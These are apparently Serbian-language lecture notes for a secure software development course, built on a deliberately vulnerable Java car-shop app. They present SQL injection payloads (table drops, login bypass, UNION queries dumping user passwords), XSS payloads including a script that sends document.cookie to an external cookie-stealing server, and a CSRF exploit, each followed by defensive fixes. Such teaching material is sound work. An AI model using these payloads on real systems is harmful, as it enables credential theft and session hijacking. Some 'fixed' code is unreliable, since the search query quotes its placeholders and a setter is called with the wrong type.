## Uvod

Solarwinds hack - drzavni agenti odredjenih zemalja, politicke licnosti su reagovale na hack.

Microsoft - PrintNightmare - svi racunari od Windows 7-10 su bili izlozeni napadu - servis za stampanje (printing spooler) je bio napadnut - Remote Code Execution

Argentina Leaks - Data Leaks - curenje licnih informacija o ljudima

Aplikativni sloj - Developeri - 70% propusta - bezbednost - regularan proces u razvoju softvera, nego naknadno uvodjenje (skuplje je, jer je stvoreni kod teze modifikovati)

**Napadaci i pretnje**

- Security Reserachers - nemaju zle namere, bave se napadima i odbranama da bi postigli nova znanja
- Nation State Hackers - drzavni agenti: raspolazu sa neogranicenim sredstvima, tesko ih je spreciti
- Hacktivists (Anonymus) - motivacija napada je aktivizam
- Organized Crime Hackers (organizovani kriminalci) - industrijska spijunaza, konkurencija trzista
- Terrorist Hackers (teroristi) - konfuzija medju medijskim sredstvima
- Insiders (insajderi) - u okviru samih organizacija postoje ljudi koji zele da im nanesu stetu
- Opportunistic - napad jer su napadaci imali priliku da ga izvrse

**Sigurnost**

Poverljivost (Secrecy) - sprecavanje otkrivanja osetljivih informacija
Integritet (Integrity) - odrzavanje konzistentnosti, tacnosti i pouzdanosti podataka
Dostupnost (Availability) - garancija pouzdanog pristupa informacijama od strane autorizovanih osoba
Autentifikacija (Authentication) - utvrdjivanje identiteta pojedinca
Autorizacija (Authorization) - osiguravanje prava, privilegija ili dozvola koje mogu samo neki pojedinci da izvrse
Neporecivost (Non-repudiation) - garantuje se da je osoba izvrsila akciju bez mogucnosti poricanja

**Terminologija**

![](./assets/1.png)

- Imovina (Asset) - bilo sta sto je bitno da zastitimo (med. podaci, kor. podaci, ...)
- Stejkholderi - ljudi koji zahtevaju sigurnost (placaju)
- Protivmere (counter measures) - umanjuju rizik
- Rizik - kome imovina moze da bude izlozena
- Napadaci - iskoriscavaju/ostecuju imovinu
- Pretnja - napadaci predstavljaju pretnju ka imovini, a pretnja povecava rizik
- Ranjivost - eksploatisu je napadaci
- Uticaj - napadaci iskorisavaju pretnju koja ima uticaj da umanji imovinu

**Procesi sigurnog razvoja**
Jasne instrukcije i koraci se postuju, kako ne bi doslo do propusta.

**Git osnove**

- git add
- git commit
- git pull
- git push
- git branch

![](./assets/2.png)

## IntelliJ IDEA

Pokretanje projekta:

```
git clone https://github.com/MilanStarcevic/SecureSoftwareDevelopment
cd ./SecureSoftwareDevelopment
git checkout uvod
```

- CTRL + ALT + Shift + S - precica za namestanje Java verzije

![](./assets/4.png)

![](./assets/3.png)

Resenje u najgorem slucaju (clean + install):
![](./assets/5.png)

- Ulazak na stranicu: localhost:8080 (Tomcat started on port(s): 8080)

Ukoliko smo se vec ulogovali, brisemo sessionid (cookie).

![](./assets/12.png)

- username: bruce, password: wayne

## Projekat

- Prodavnica automobila
- User: pretraga, kupovina, komentarisanje automobila
- Admin: pretraga, upravljanje korisnicima
- Arhitektura: Front - HTTP -> Controller -> Repository -> Baza
- Domain: Car, User, Comment

#### Zadatak 1

- Dodavanje godine proizvodnje automobilima
- Dodavanje opcije za dodavanje godine u detaljima automobila
- resources/data.sql, scheme.sql

```md
car.html

<div class="form-group">
  <label for="yearOfManufacture">Year</label>
  <input
    type="text"
    id="yearOfManufacture"
    name="yearOfManufacture"
    class="form-control"
    th:value="${car.yearOfManufacture}"
  />
</div>
```

```md
cars.html

<table class="table">
    <thead>
    <tr>
        <th scope="col">#</th>
        <th scope="col">Model</th>
        <th scope="col">Manufacturer</th>
        <th scope="col">Year</th>
        <th scope="col">Price</th>
        <th scope="col">Wholesale Price</th>
        <th></th>
    </tr>
    </thead>
    <tbody id="carsTableContent">
    <tr th:each="car: ${cars}">
        <td th:text="${car.id}"></td>
        <td th:text="${car.model}"></td>
        <td th:text="${car.manufacturer}"></td>
        <td th:text="${car.yearOfManufacture}"></td>
        <td th:text="${car.price}"></td>
        <td th:text="${car.wholesalePrice}"></td>
        <td><a th:href="@{/cars(id=${car.id})}">Details</a></td>
    </tr>
    </tbody>
</table>
```

```md
cars.html

<template id="row-template">
    <tr>
        <td>id</td>
        <td>model</td>
        <td>manufacturer</td>
        <td>year</td>
        <td>price</td>
        <td>wholesale price</td>
        <td>view profile</td>
    </tr>
</template>
<script>
    function addRow(car) {
        const template = document.getElementById('row-template');
        const row = document.importNode(template.content, true);
        const tds = row.querySelectorAll('td');

        tds[0].textContent = car.id;
        tds[1].textContent = car.model;
        tds[2].textContent = car.manufacturer;
        tds[3].textContent = car.yearOfManufacture;
        tds[4].textContent = car.price;
        tds[5].textContent = car.wholesalePrice;
        tds[6].innerHTML = `<a href="/cars?id=${car.id}">Details</a>`;

        const tbody = document.querySelector('tbody');
        tbody.appendChild(row);
    }

</script>
```

```md
data.sql

insert into cars(price, wholesalePrice, model, manufacturer, yearOfManufacture)
values (423, 300, 'Civic', 'Honda', '2010'),
(350, 200, 'Focus', 'Ford', '2015');
```

```md
schema.sql

create table cars
(
id int NOT NULL AUTO_INCREMENT,
price double NOT NULL,
wholesalePrice double NOT NULL,
model varchar(255) NOT NULL,
manufacturer varchar(255) NOT NULL,
yearOfManufacture varchar(255) NOT NULL,
PRIMARY KEY (ID)
);
```

```md
Car.java

private String yearOfManufacture;

public String getYearOfManufacture() {
return yearOfManufacture;
}

public void setYearOfManufacture(String yearOfManufacture) {
this.yearOfManufacture = yearOfManufacture;
}

public Car(Integer id, double price, double wholesalePrice, String model, String manufacturer, String yearOfManufacture) {
this.id = id;
this.price = price;
this.wholesalePrice = wholesalePrice;
this.model = model;
this.manufacturer = manufacturer;
this.yearOfManufacture = yearOfManufacture;
}
```

```md
CarRepository.java

public Car findById(String id) {
String sqlQuery = "SELECT id, price, wholesalePrice, model, manufacturer, yearOfManufacture FROM cars WHERE id=" + id;
try (Connection connection = dataSource.getConnection();
Statement statement = connection.createStatement();
ResultSet rs = statement.executeQuery(sqlQuery)) {
if (rs.next()) {
return createCar(rs);
}
} catch (SQLException e) {
e.printStackTrace();
}
return null;
}

public void update(int id, Car car) {
String sqlQuery = "UPDATE cars SET price = ?, wholesalePrice = ?, model = ?, manufacturer = ?, yearOfManufacture = ? WHERE id=" + id;
try (Connection connection = dataSource.getConnection();
PreparedStatement statement = connection.prepareStatement(sqlQuery)) {
statement.setDouble(1, car.getPrice());
statement.setDouble(2, car.getWholesalePrice());
statement.setString(3, car.getModel());
statement.setString(4, car.getManufacturer());
statement.setInt(5, car.getYearOfManufacture());
statement.executeUpdate();
} catch (SQLException e) {
e.printStackTrace();
}
}

public List<Car> search(String searchQuery) throws SQLException {
List<Car> cars = new ArrayList<>();
String sqlQuery =
"SELECT id, price, wholesalePrice, model, manufacturer, yearOfManufacture FROM cars WHERE UPPER(model) LIKE UPPER('%" + searchQuery + "%')" +
"OR UPPER(manufacturer) LIKE UPPER('%" + searchQuery + "%')" +
"OR UPPER(yearOfManufacture) LIKE UPPER('%" + searchQuery + "%')";
try (Connection connection = dataSource.getConnection();
Statement statement = connection.createStatement();
ResultSet rs = statement.executeQuery(sqlQuery)) {
while (rs.next()) {
cars.add(createCar(rs));
}
}
return cars;
}

public List<Car> getAll() {
List<Car> cars = new ArrayList<>();
String sqlQuery = "SELECT id, price, wholesalePrice, model, manufacturer, yearOfManufacture FROM " + CARS_TABLE;
try (Connection connection = dataSource.getConnection();
Statement statement = connection.createStatement();
ResultSet rs = statement.executeQuery(sqlQuery)) {
while (rs.next()) {
cars.add(createCar(rs));
}
} catch (SQLException e) {
e.printStackTrace();
}
return cars;
}

private Car createCar(ResultSet rs) throws SQLException {
int id = rs.getInt(1);
double price = rs.getDouble(2);
double wholesalePrice = rs.getDouble(3);
String model = rs.getString(4);
String manufacturer = rs.getString(5);
String yearOfManufacture = rs.getString(6);
return new Car(id, price, wholesalePrice, model, manufacturer, yearOfManufacture);
}
```

### SQL Injection

Javlja se u aplikacijama koje koriste relacione baze podataka.

#### Primer

![](./assets/6.png)
![](./assets/7.png)

- Brisanje tabele subscriptions ( -- su komentar u sql-u)

```
sql

INSERT INTO subscribtions(email) VALUES ('" + email + "')"

INSERT INTO subscribtions(email) VALUES ('jh3@gmail.com'); DROP TABLE subscriptions -- ')"
```

Napadač treba da zna koje tabele postoje, kako izgleda baza i koja biblioteka se nalazi na serveru (H2, SQLite).

![](./assets/8.png)

Potrebna je sanitizacija/obrada input-a. Nismo razmatrali da li je u polju za email unet email. Nije validiran email.

- VALIDACIJA se radi i na frontendu i na backendu.
- identična je i na frontendu i na backendu
- što restriktivnija
- whitelist umesto blacklist pristupa (pristupi kod kojih mi kao vlasnici aplikacije zelimo da ogranicimo sta korisnik sme da unese u tekstualno polje; blacklist - jedna lista u kojoj su definisani entiteti koje korisnik ne sme da unese; whitelist - koje entitete(znakove) sme da unese korisnik) -> whitelist (a-z, 0-9, @, .), blacklist je rizicniji jer moze da dodje do propusta sta nije pravilan unos

Validacija nije dovoljna, jer moze da se izvrsi http zahtev bez korišćenja korisnickog interfejsa. Takodje, u search polju nema striktnog formata.

- PARAMETRIZOVANI UPITI - (Java - Prepared Statement, .NET - SqlCommand); Razdvaja query i podatke (?) koje se šalju bazi. Aplikacija priprema SQL Query, a zatim aplikacija šalje podatke. Čak i 'drop table' bi se tretirao kao podataka, i neće se izvršiti.
- ORM - Object Relation Mapping - table predstavimo klasama, a redove predstavimo objektima. Komunikacija sa bazom se formira tako što kreiramo objekte i objekte čuvamo u bazi. Odvajanje podataka i query-a.

```
class Product {
    String name;
    int price;
}

dbSession.save(new Product('prod', 0));
```

Posledice SQL napada: poverljivost (dođemo do poverljivih podataka), autentifikacija (ulogujemo se kao neki drugi korisnik i pristupimo sistemu), autorizacija (promenimo prava autorizacije), integritet (brisanje tabela, podataka...)

NoSQL baze su takođe ranjive na injection napade.

#### Primer

SQL Injection napada na formi za prijavu. Napadač posmatra input polja, URL (umesto parametra neki zlonamerni kod), desni klik - inspect - source code (da li ima script taga gde moze da ubaci svoju zlonamernu komandu).
Pretpostavka koji se upit izvršava u pozadini. Username + password = pretpostavka da je upit:

```
SELECT * FROM ? WHERE username='<username>' AND password='<password>'

admin'; --
' OR 1=1 -- (1 = 1 uvek vraca true, + pretpostavka da se uzima prvi korisnik iz liste vracenih)
' OR 1=1 LIMIT 1 -- (ili)
```

#### Zadatak 2

![](./assets/10.png)
![](./assets/9.png)

- Na stranici localhost:8080/cars?id=1 preko forme za dodavanje komentara izvrsiti SQL napad koji dodaje novi automobil u tabelu cars

```
String query = "insert into comments(carId, userId, comment) " +
                "values (" + comment.getCarId() + ", " + comment.getUserId() + ", '" + comment.getComment() + "')";

neki komentar'); insert into cars(price, wholesalePrice, model, manufacturer) values ( '200', '300', 'BMW', 'Germany'); --
```

- Preko search polja dodati novi automobil u tabelu cars

![](./assets/11.png)

/comments endpoint -> create(Comment comment)

```
"SELECT id, price, wholesalePrice, model, manufacturer FROM cars WHERE UPPER(model) LIKE UPPER('%" + searchQuery + "%')" +
                        "OR UPPER(manufacturer) LIKE UPPER('%" + searchQuery + "%')";

neki komentar'); insert into cars(price, wholesalePrice, model, manufacturer) values ( '200', '300', 'X5', 'BMW'); --


honda'); union select 1,2,3,4,5 -- (ispise koji su parametri redom -> query vraca 5 vrednosti)
honda'); union select 1,2,3,4,5 table_name from information_schema.tables -- (u svakoj bazi se nalazi i daje meta informacije o bazi; h2.sql baza - h2version() vraca neki broj ako se radi o h2 bazi)
honda'); union select 1,2,3,h2version(),5 table_name from information_schema.tables -- (verzija baze - pogledati ne internetu poznate bagove baze)

honda'); union select 1,2,3,h2version(),column_name from information_schema.columns where table_name='users'--
honda'); union select 1,2,3,username,password from users --
```

#### Primer zaštite

- Zaštititi prijavu korisnika od SQL injection napada: UserRepository/validCredentials

```
public boolean validCredentials(String username, String password) {
    String query = "SELECT username FROM users WHERE username='" + username + "' AND password='" + password + "'";
    try (Connection connection = dataSource.getConnection();
            Statement statement = connection.createStatement();
            ResultSet rs = statement.executeQuery(query)) {
        return rs.next();
    } catch (SQLException e) {
        e.printStackTrace();
    }
    return false;
}
```

```
public boolean validCredentials(String username, String password) {
    String query = "SELECT username FROM users WHERE username=? AND password=?";
    try (Connection connection = dataSource.getConnection();
            PreparedStatement preparedStatement = connection.prepareStatement(query);
            ) {
        preparedStatement.setString(1, username);
        preparedStatement.setString(2, password);
        ResultSet rs = preparedStatement.executeQuery();
        return rs.next();
    } catch (SQLException e) {
        e.printStackTrace();
    }
    return false;
}
```

#### Zadatak 3

- Zastititi dodavanje komentara od SQL injection napada

```
public void create(Comment comment) {
    String query = "insert into comments(carId, userId, comment) " +
            "values (" + comment.getCarId() + ", " + comment.getUserId() + ", '" + comment.getComment() + "')";

    try (Connection connection = dataSource.getConnection();
            Statement statement = connection.createStatement();
    ) {
        statement.executeUpdate(query);
    } catch (SQLException e) {
        e.printStackTrace();
    }
}
```

```
public void create(Comment comment) {
    String query = "insert into comments(carId, userId, comment) " +
                "values (?, ?, ?)";

    try (Connection connection = dataSource.getConnection();
            PreparedStatement ps = connection.prepareStatement(query);
    ) {
        ps.setInt(1, comment.getCarId());
        ps.setInt(2, comment.getUserId());
        ps.setString(3, comment.getComment());
        ps.executeUpdate();
    } catch (SQLException e) {
        e.printStackTrace();
    }
}
```

- Zastititi pretragu od SQL injection napada

```
public List<Car> search(String searchQuery) throws SQLException {
    List<Car> cars = new ArrayList<>();
    String sqlQuery =
            "SELECT id, price, wholesalePrice, model, manufacturer FROM cars WHERE UPPER(model) LIKE UPPER('%" + '?' + "%')" +
                    "OR UPPER(manufacturer) LIKE UPPER('%" +'?' + "%')";
    try (Connection connection = dataSource.getConnection();
            PreparedStatement statement = connection.prepareStatement(sqlQuery);
            ) {
        statement.setString(1, searchQuery);
        statement.setString(2, searchQuery);
        ResultSet rs = statement.executeQuery();
        while (rs.next()) {
            cars.add(createCar(rs));
        }
    }
    return cars;
}
```

### Cross-site Scripting (XSS)

Kod aplikacija koje prikazuju podatke na strani korisnika se javlja. Napad na pretrazivac korisnika, ne na server.

Preko linka ili preko plugin-a je korisnik ranjiv.

![](./assets/13.png)

1. Uskladisteni XSS (perzistentni) -
2. Reflektovani XSS (ne-perzistentni): sever-side/client-side

- Ukladisteni: Kada se korisnikov unos cuva na bazi servera. Unos preko komentara/foruma, bilog kojeg polje ciji se sadrzaj cuva u bazi. Stranicu sa zlonamernim kodom moze da otvori bilo koji korisnik. Skripta(zlonamerni kod) zivi zauvek. Mozemo da napadnemo sve korisnike.
- Server-side XSS: Kada se korisnikov unos ispisuje na stranici korisnika (prikazuje se). Npr. rezultat pretrage, greska web sajta(error 404 + zasto je nastao error - korisnikov unos)... Potreban nam je deo ili ceo unos korisnika da bude ispisan. Targetira odredjenog korisnika - mora da joj posalje zlonamerni link. Vraca pretrazivac neku stranicu - u komentaru error 404 se izvrsava zlonamerni kod na pretrazivacu zrtve.

![](./assets/14.png)

zameni sa:

![](./assets/15.png)

Nas kod ide do servera: Server formira stranicu na kojoj je nas zlonamerni kod i vraca je zrtvi.

- Client-side XSS (DOM based): Korisnikov unos se ispisuje na stranici. Napadac ponovo salje zlonamerni link. Sada se zlonamerni kod preko javascript-a ubacuje u stranicu, ne ide do servera. Zatim pretrazivac izvrsava taj zlonamerni kod. Targetira odredjenog korisnika.

![](./assets/16.png)

Posledice: poverljivost (POST zahtev ka serveru, slanje podataka sa stranice napadacu), integritet (izmena podataka sa korisnickih privilegijama), autentifikacija i autorizacija (cookie - kradja sesije, eskalacije privilegija), reputacija (ubacivanje neprikladnog sadrzaja na sajt)

#### Server sesija

Uspostavlja se posle autentifikacije (login-a), zavrsava se nakon logout-a ili nakon nekog definisanog isteka vremena.

SessionID -> kada god se salje zahtev ka sajtu salje se i SessionID. Server moze da prepozna da smo to stvarno mi i moze da nam posalje odgovarajuce podatke. SessionID se cuva kod nas preko cookie-ja. Cookie se koristi i da prati ono sto pretrazuju korisnici na web serveru, da bi nam bolje reklamirali proizvode.

#### Primer - prikazivanje cookie-ja

Unos od korisnika se prikazuje na stranici:

![](./assets/17.png)

```
<script>alert("xss")</script>
```

Ako ne radi, ili je zasticeno ili blokira pretrazivac sadrzaj koji pocinje sa script tagom.

```
<img src='x' onerror="alert('xss')"/>
``

![](./assets/18.png)
![](./assets/19.png)
![](./assets/20.png)

```

localhost:8080/cars/search?query=<img src='x' onerror="alert('xss')/>"/>

```

<img src='x' onerror="alert('Your cookie: ' + document.cookie)"/>
```

#### Zadatak

![](./assets/21.png)

- Promeniti naslov 'Car comments'

```
Honda <img src='x' onerror="document.getElementById('car-comments').textContent='Hehe'"/>
```

- Klasifikovati koja je vrsta napada izvedena
  Client-side XSS - izvrsava se javascript kod.

- Ukrasti cookie iz browsera

![](./assets/22.png)

Samo se zameni u application sessionID sa tudjim, i mi zapravo saljemo zahtevi u ime nekog drugog.

- POST -> https://securitytest-server.azurewebsites.net/cookiestealer

```
<script>
fetch('https://securitytest-server.azurewebsites.net/cookiestealer', {
                method: 'POST',
                body: JSON.stringify(document.cookie),
                headers: {
                    'Content-Type': 'application/json'
                }
            })
</script>
```

Kursor preko - da bi se videlo gde vodi link pre nego sto kliknemo.

- headers: {'Content-type':'application/json'}
- Videti sve ukradene cookie-je na https://securitytest-server.azurewebsites.net/cookies

Primer zastite:

- Validacija unosa, da ne ubacujemo cist tekst na stranicu + whitelist / ili zamena blacklist karaktera enkodovanim tekstom
- Koriscenje sigurnih outputting alata iz framework-a - sve skripte bi se ispisivale kao tekst
- Sanitizacija nad izlaznim podacima!
- Nikad ne praviti sopstvene sanitizere.
- http://owasp.org/www-community/xss-filter-evasion-cheatsheet
- Java: HtmlUtils.htmlEscape
- .NET: System.Web.Security.AntiXss.AntiXssEncoder

![](./assets/23.png)

Na poslednjem primeru se ni ne vidi da se poziva neka funkcija (html enkodovan kod).

- Koristiti textContent umesto innerHTML. Tako se tumaci kao obican tekst unos korisnika.
- th:text, a ne th:utext (unescaped text)
- Angular automatski sanitizira sve outpute (moze da se zaobizdje sa nekoliko linija koda)

```
cars.html

function updateSearchTerm(searchQuery) {
    const searchTerm = document.getElementById('searchTerm');
    searchTerm.textContent = searchQuery;
    searchTerm.parentElement.classList.remove('invisible');
}
```

Ranjivost komentara:

```
<script>
    window.addEventListener('load', function() {
        document.getElementById("createComment").addEventListener("click", function () {
            const comment = document.getElementById("addComment").value;

            fetch('/comments', {
                method: 'POST',
                body: JSON.stringify({
                    carId: carId,
                    comment: comment
                }),
                headers: {
                    'Content-Type': 'application/json'
                }
            }).then(function() { window.location.reload(); });
        });
    });
</script>
```

```
<script>
    window.addEventListener('load', function() {
        document.getElementById("createComment").addEventListener("click", function () {
            const comment = document.getElementById("addComment").textContent;

            fetch('/comments', {
                method: 'POST',
                body: JSON.stringify({
                    carId: carId,
                    comment: comment
                }),
                headers: {
                    'Content-Type': 'application/json'
                }
            }).then(function() { window.location.reload(); });
        });
    });
</script>
```

- developer.mozilla.org/en-US/docs/Web/API/Fetch_API
- Network prikazuje sve pozive, tj. sav promet -> promet izmedju browsera i servera, Response Headers, Request Headers, Payload (poslato u okviru bodyja)

### Cross-site Request Forgery (CSRF)

Napadac navodi zrtvu da dok ima aktivnu sesiju, izvrsi neku operaciju, bez znanja zrtve.

Sesija se uspostavlja posle logina (autentifikacije), i traje dok se korisnik ne izloguje. Identifikuje se pomocu cookie-ja.

![](./assets/24.png)

![](./assets/25.png)

![](./assets/26.png)

#### Primer

```
function exploit() {
    // Scripted CSRF Request
    const formData = new FormData();
    // key value pairs
    const ID = '1';
    formData.append('id', 1);
    formData.append('firstName', 'Bezbedno');
    formData.append('lastName', 'Putovanje');
    fetch('http://localhost:8080/update-person', {
        method: 'POST',
        body: formData,
        credentials: 'include'
    })
}
```

#### Zaštita

![](./assets/27.png)

![](./assets/28.png)

![](./assets/29.png)

![](./assets/30.png)

![](./assets/31.png)

![](./assets/32.png)

### Autorizacija

![](./assets/33.png)

Na frontendu, prikazivanje/sakrivanje u zavisnosti od permisija:
![](./assets/34)

Napraviti permisije u bazi:

![](./assets/35.png)

![](./assets/36.png)
